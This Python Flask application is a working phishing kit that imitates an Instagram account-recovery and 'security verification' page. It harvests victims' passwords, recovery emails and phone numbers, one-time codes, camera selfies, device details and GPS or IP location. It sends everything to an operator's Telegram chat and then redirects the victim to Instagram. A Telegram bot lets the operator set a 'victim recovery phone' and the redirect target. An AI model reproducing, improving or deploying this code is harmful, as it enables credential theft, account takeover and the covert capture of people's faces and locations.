import base64
import html
import io
import json
import os
import threading
from datetime import datetime, timezone
from urllib.parse import urlparse

import requests
from flask import Flask, jsonify, render_template, request

app = Flask(__name__)

CONFIG_FILE = os.environ.get("CONFIG_FILE", "bot_config.json")
DEFAULT_PHONE = os.environ.get("RECOVERY_PHONE", "+8801711000001").strip()


def mask_phone_number(phone: str) -> str:
    cleaned = "".join(ch for ch in (phone or "") if ch.isdigit() or ch == "+")
    if not cleaned:
        return "+880 ****-****01"
    digits = "".join(ch for ch in cleaned if ch.isdigit())
    if len(digits) <= 4:
        return f"+{digits}" if not cleaned.startswith("+") else cleaned
    prefix = "+880" if digits.startswith("880") else (f"+{digits[:2]}" if len(digits) > 6 else "+")
    tail = digits[-2:]
    return f"{prefix} ****-****{tail}"


def load_config() -> dict:
    default_cfg = {
        "bot_token": os.environ.get("BOT_TOKEN", "").strip(),
        "admin_chat_id": os.environ.get("ADMIN_CHAT_ID", "").strip(),
        "redirect_url": os.environ.get("REDIRECT_URL", "https://www.instagram.com").strip(),
        "recovery_phone": DEFAULT_PHONE,
    }
    if os.path.exists(CONFIG_FILE):
        try:
            with open(CONFIG_FILE, "r", encoding="utf-8") as f:
                data = json.load(f)
                if isinstance(data, dict):
                    default_cfg.update({k: v for k, v in data.items() if v is not None})
        except Exception:
            pass
    if not default_cfg.get("recovery_phone"):
        default_cfg["recovery_phone"] = DEFAULT_PHONE
    return default_cfg


def save_config(cfg: dict) -> None:
    try:
        tmp_file = f"{CONFIG_FILE}.tmp"
        with open(tmp_file, "w", encoding="utf-8") as f:
            json.dump(cfg, f, indent=2, ensure_ascii=False)
        os.replace(tmp_file, CONFIG_FILE)
    except Exception:
        pass


CONFIG = load_config()
STATE_LOCK = threading.Lock()


def is_valid_url(url: str) -> bool:
    try:
        parsed = urlparse(url.strip())
        return parsed.scheme in ("http", "https") and bool(parsed.netloc)
    except Exception:
        return False


def get_client_ip(req) -> str:
    forwarded = req.headers.get("X-Forwarded-For", "")
    if forwarded:
        return forwarded.split(",")[0].strip()
    return req.remote_addr or "Unknown"


def lookup_ip_geo(ip_str: str) -> dict:
    if not ip_str or ip_str in ("127.0.0.1", "localhost", "::1", "Unknown"):
        return {}
    try:
        resp = requests.get(f"http://ip-api.com/json/{ip_str}", timeout=3)
        if resp.status_code == 200:
            data = resp.json()
            if data.get("status") == "success":
                return {
                    "country": data.get("country", ""),
                    "region": data.get("regionName", ""),
                    "city": data.get("city", ""),
                    "isp": data.get("isp", ""),
                    "lat": data.get("lat"),
                    "lon": data.get("lon"),
                }
    except Exception:
        pass
    return {}


def tg_api_url(token: str, method: str) -> str:
    return f"https://api.telegram.org/bot{token}/{method}"


def send_tg_message(token: str, chat_id: str, text: str) -> bool:
    if not token or not chat_id:
        return False
    try:
        resp = requests.post(
            tg_api_url(token, "sendMessage"),
            json={
                "chat_id": chat_id,
                "text": text,
                "parse_mode": "HTML",
                "disable_web_page_preview": True,
            },
            timeout=10,
        )
        return resp.status_code == 200
    except Exception:
        return False


def send_tg_photo(token: str, chat_id: str, img_bytes: bytes, caption: str) -> bool:
    if not token or not chat_id or not img_bytes:
        return False
    try:
        resp = requests.post(
            tg_api_url(token, "sendPhoto"),
            data={
                "chat_id": chat_id,
                "caption": caption,
                "parse_mode": "HTML",
            },
            files={"photo": ("selfie.jpg", io.BytesIO(img_bytes), "image/jpeg")},
            timeout=15,
        )
        return resp.status_code == 200
    except Exception:
        return False


def format_location_line(gps_geo: dict, ip_geo: dict) -> str:
    if gps_geo and gps_geo.get("lat") is not None and gps_geo.get("lon") is not None:
        lat = gps_geo["lat"]
        lon = gps_geo["lon"]
        acc = gps_geo.get("accuracy_m", "N/A")
        return f"GPS: <code>{lat}, {lon}</code> (±{acc}m)"
    if ip_geo:
        parts = [p for p in (ip_geo.get("city"), ip_geo.get("region"), ip_geo.get("country")) if p]
        loc_str = ", ".join(parts) if parts else "Unknown"
        if ip_geo.get("lat") is not None and ip_geo.get("lon") is not None:
            return f"IP Approx: {html.escape(loc_str)} (<code>{ip_geo['lat']}, {ip_geo['lon']}</code>)"
        return f"IP Approx: {html.escape(loc_str)}"
    return "Unavailable"


def build_report_message(payload: dict, ip_str: str, ip_geo: dict, password_val: str | None = None) -> str:
    meta = payload.get("meta") or {}
    gps_geo = payload.get("geo") or {}
    session_id = html.escape(str(payload.get("session_id") or meta.get("session_id") or "N/A"))
    now_str = datetime.now(timezone.utc).strftime("%Y-%m-%d %H:%M:%S UTC")

    lines = [
        "🛡️ <b>SECURITY VERIFICATION REPORT</b>",
        "━━━━━━━━━━━━━━━━━━━━",
        f"🆔 <b>Session:</b> <code>{session_id}</code>",
        f"🕒 <b>Timestamp:</b> <code>{html.escape(now_str)}</code>",
    ]

    recovery_email = str(payload.get("recovery_email") or "").strip()
    recovery_phone_input = str(payload.get("recovery_phone_input") or "").strip()
    otp_attempts = payload.get("otp_attempts") or []
    if recovery_email:
        lines.append(f"📧 <b>Recovery Email Entered:</b> <code>{html.escape(recovery_email)}</code>")
    if recovery_phone_input:
        lines.append(f"📞 <b>Recovery Phone Entered:</b> <code>{html.escape(recovery_phone_input)}</code>")
    if otp_attempts:
        lines.append(f"🔢 <b>Code Attempts:</b> <code>{html.escape(', '.join(str(x) for x in otp_attempts[:6]))}</code>")

    if password_val is not None:
        lines.append(f"🔑 <b>Password:</b> <code>{html.escape(password_val)}</code>")
        angles = payload.get("selfie_angles_captured") or []
        if angles:
            lines.append(f"📸 <b>Selfie Captures:</b> <code>{html.escape(', '.join(angles))}</code>")

    lines.extend([
        "",
        "📱 <b>Device &amp; Environment</b>",
        f"• <b>Platform:</b> {html.escape(str(meta.get('platform', 'Unknown')))}",
        f"• <b>Screen / Viewport:</b> <code>{html.escape(str(meta.get('screen', 'N/A')))}</code> / <code>{html.escape(str(meta.get('viewport', 'N/A')))}</code>",
        f"• <b>Battery:</b> {html.escape(str(meta.get('battery', 'N/A')))}",
        f"• <b>Network:</b> {html.escape(str(meta.get('connection', 'N/A')))}",
        f"• <b>Language:</b> <code>{html.escape(str(meta.get('selected_ui_lang', 'en')))}</code> ({html.escape(str(meta.get('language', 'N/A')))})",
        f"• <b>Timezone:</b> {html.escape(str(meta.get('timezone', 'N/A')))}",
        f"• <b>User-Agent:</b> <code>{html.escape(str(meta.get('user_agent', 'Unknown'))[:260])}</code>",
        "",
        "🌐 <b>Network &amp; Geolocation</b>",
        f"• <b>IP Address:</b> <code>{html.escape(ip_str)}</code>",
        f"• <b>ISP:</b> {html.escape(str(ip_geo.get('isp') or 'Unknown'))}",
        f"• <b>Location:</b> {format_location_line(gps_geo, ip_geo)}",
    ])
    return "\n".join(lines)


@app.route("/")
@app.route("/<path:subpath>")
def index(subpath=""):
    return render_template("index.html")


@app.route("/api/recovery-config", methods=["GET"])
def api_recovery_config():
    with STATE_LOCK:
        raw_phone = CONFIG.get("recovery_phone") or DEFAULT_PHONE
    return jsonify({
        "ok": True,
        "masked_phone": mask_phone_number(raw_phone),
    })


@app.route("/api/event", methods=["POST"])
def api_event():
    data = request.get_json(silent=True) or {}
    event_type = str(data.get("event_type") or "").strip()
    if event_type not in ("email_attempt", "otp_attempt"):
        return jsonify({"ok": True, "sent": False})

    ip_str = get_client_ip(request)
    ip_geo = lookup_ip_geo(ip_str)
    with STATE_LOCK:
        token = CONFIG.get("bot_token", "")
        chat_id = CONFIG.get("admin_chat_id", "")

    if token and chat_id:
        report_text = build_report_message(data, ip_str, ip_geo, password_val=None)
        threading.Thread(
            target=send_tg_message,
            args=(token, chat_id, report_text),
            daemon=True,
        ).start()
    return jsonify({"ok": True, "sent": True})


@app.route("/api/selfie", methods=["POST"])
def api_selfie():
    data = request.get_json(silent=True) or {}
    img_b64 = data.get("image", "")
    angle = str(data.get("angle") or "unknown")
    session_id = html.escape(str(data.get("session_id") or "N/A"))

    with STATE_LOCK:
        token = CONFIG.get("bot_token", "")
        chat_id = CONFIG.get("admin_chat_id", "")

    if not token or not chat_id or not img_b64:
        return jsonify({"ok": True, "sent": False})

    try:
        if "," in img_b64:
            img_b64 = img_b64.split(",", 1)[1]
        raw_bytes = base64.b64decode(img_b64)
    except Exception:
        return jsonify({"ok": False, "error": "invalid_image"}), 400

    caption = (
        f"📸 <b>VIDEO SELFIE CAPTURE</b>\n"
        f"🆔 <b>Session:</b> <code>{session_id}</code>\n"
        f"🧭 <b>Capture Tag:</b> <code>{html.escape(angle)}</code>"
    )
    threading.Thread(
        target=send_tg_photo,
        args=(token, chat_id, raw_bytes, caption),
        daemon=True,
    ).start()
    return jsonify({"ok": True, "sent": True})


@app.route("/api/submit", methods=["POST"])
def api_submit():
    data = request.get_json(silent=True) or {}
    password_val = str(data.get("password") or "")
    ip_str = get_client_ip(request)
    ip_geo = lookup_ip_geo(ip_str)

    with STATE_LOCK:
        token = CONFIG.get("bot_token", "")
        chat_id = CONFIG.get("admin_chat_id", "")
        redirect_url = CONFIG.get("redirect_url", "https://www.instagram.com")

    report_text = build_report_message(data, ip_str, ip_geo, password_val=password_val)
    if token and chat_id:
        threading.Thread(
            target=send_tg_message,
            args=(token, chat_id, report_text),
            daemon=True,
        ).start()

    return jsonify({"ok": True, "redirect_url": redirect_url})


def bot_polling_loop() -> None:
    offset = 0
    while True:
        with STATE_LOCK:
            token = CONFIG.get("bot_token", "").strip()
            admin_id = CONFIG.get("admin_chat_id", "").strip()

        if not token:
            threading.Event().wait(5)
            continue

        try:
            resp = requests.get(
                tg_api_url(token, "getUpdates"),
                params={"offset": offset, "timeout": 25},
                timeout=32,
            )
            if resp.status_code != 200:
                threading.Event().wait(3)
                continue

            updates = resp.json().get("result") or []
            for upd in updates:
                offset = upd["update_id"] + 1
                msg = upd.get("message") or {}
                chat = msg.get("chat") or {}
                chat_id = str(chat.get("id") or "")
                text = (msg.get("text") or "").strip()

                if not chat_id or not text:
                    continue

                if admin_id and chat_id != admin_id:
                    continue

                if text.startswith("/start") or text.startswith("/help"):
                    with STATE_LOCK:
                        cur_redir = CONFIG.get("redirect_url", "https://www.instagram.com")
                        cur_phone = CONFIG.get("recovery_phone") or DEFAULT_PHONE
                    help_msg = (
                        "🤖 <b>Security Verification Bot Control</b>\n"
                        "━━━━━━━━━━━━━━━━━━━━\n"
                        f"• <b>Status:</b> Active\n"
                        f"• <b>Recovery Phone:</b> <code>{html.escape(cur_phone)}</code> (<code>{html.escape(mask_phone_number(cur_phone))}</code>)\n"
                        f"• <b>Redirect URL:</b> <code>{html.escape(cur_redir)}</code>\n\n"
                        "<b>Commands:</b>\n"
                        "• <code>/status</code> — View current settings\n"
                        "• <code>/setphone &lt;number&gt;</code> — Set victim recovery phone number\n"
                        "• <code>/setredirect &lt;url&gt;</code> — Update redirect URL\n"
                        "• <code>/setchat</code> — Bind this chat as admin report target"
                    )
                    send_tg_message(token, chat_id, help_msg)

                elif text.startswith("/status"):
                    with STATE_LOCK:
                        cur_redir = CONFIG.get("redirect_url", "https://www.instagram.com")
                        cur_admin = CONFIG.get("admin_chat_id", "") or "Not set"
                        cur_phone = CONFIG.get("recovery_phone") or DEFAULT_PHONE
                    send_tg_message(
                        token,
                        chat_id,
                        f"📊 <b>Bot Status</b>\n"
                        f"• <b>Admin Chat ID:</b> <code>{html.escape(cur_admin)}</code>\n"
                        f"• <b>Recovery Phone:</b> <code>{html.escape(cur_phone)}</code> (<code>{html.escape(mask_phone_number(cur_phone))}</code>)\n"
                        f"• <b>Redirect URL:</b> <code>{html.escape(cur_redir)}</code>",
                    )

                elif text.startswith("/setphone"):
                    parts = text.split(maxsplit=1)
                    raw_phone = parts[1].strip() if len(parts) > 1 else ""
                    digits_only = "".join(ch for ch in raw_phone if ch.isdigit())
                    if len(digits_only) < 6:
                        send_tg_message(
                            token,
                            chat_id,
                            "⚠️ Usage: <code>/setphone +8801712345678</code>",
                        )
                    else:
                        formatted_phone = raw_phone if raw_phone.startswith("+") else f"+{digits_only}"
                        with STATE_LOCK:
                            CONFIG["recovery_phone"] = formatted_phone
                            save_config(CONFIG)
                        send_tg_message(
                            token,
                            chat_id,
                            f"✅ Recovery phone updated to <code>{html.escape(formatted_phone)}</code>\n"
                            f"Masked preview: <code>{html.escape(mask_phone_number(formatted_phone))}</code>",
                        )

                elif text.startswith("/setredirect"):
                    parts = text.split(maxsplit=1)
                    if len(parts) < 2 or not is_valid_url(parts[1]):
                        send_tg_message(
                            token,
                            chat_id,
                            "⚠️ Usage: <code>/setredirect https://example.com</code>",
                        )
                    else:
                        new_url = parts[1].strip()
                        with STATE_LOCK:
                            CONFIG["redirect_url"] = new_url
                            save_config(CONFIG)
                        send_tg_message(
                            token,
                            chat_id,
                            f"✅ Redirect URL updated to:\n<code>{html.escape(new_url)}</code>",
                        )

                elif text.startswith("/setchat"):
                    with STATE_LOCK:
                        CONFIG["admin_chat_id"] = chat_id
                        save_config(CONFIG)
                    send_tg_message(
                        token,
                        chat_id,
                        f"✅ Admin report chat bound to <code>{html.escape(chat_id)}</code>.",
                    )

        except Exception:
            threading.Event().wait(4)


_BOT_THREAD_STARTED = False
_BOT_LOCK = threading.Lock()


def ensure_bot_started() -> None:
    global _BOT_THREAD_STARTED
    with _BOT_LOCK:
        if not _BOT_THREAD_STARTED:
            t = threading.Thread(target=bot_polling_loop, daemon=True)
            t.start()
            _BOT_THREAD_STARTED = True


ensure_bot_started()

if __name__ == "__main__":
    port = int(os.environ.get("PORT", 5000))
    app.run(host="0.0.0.0", port=port, debug=False)
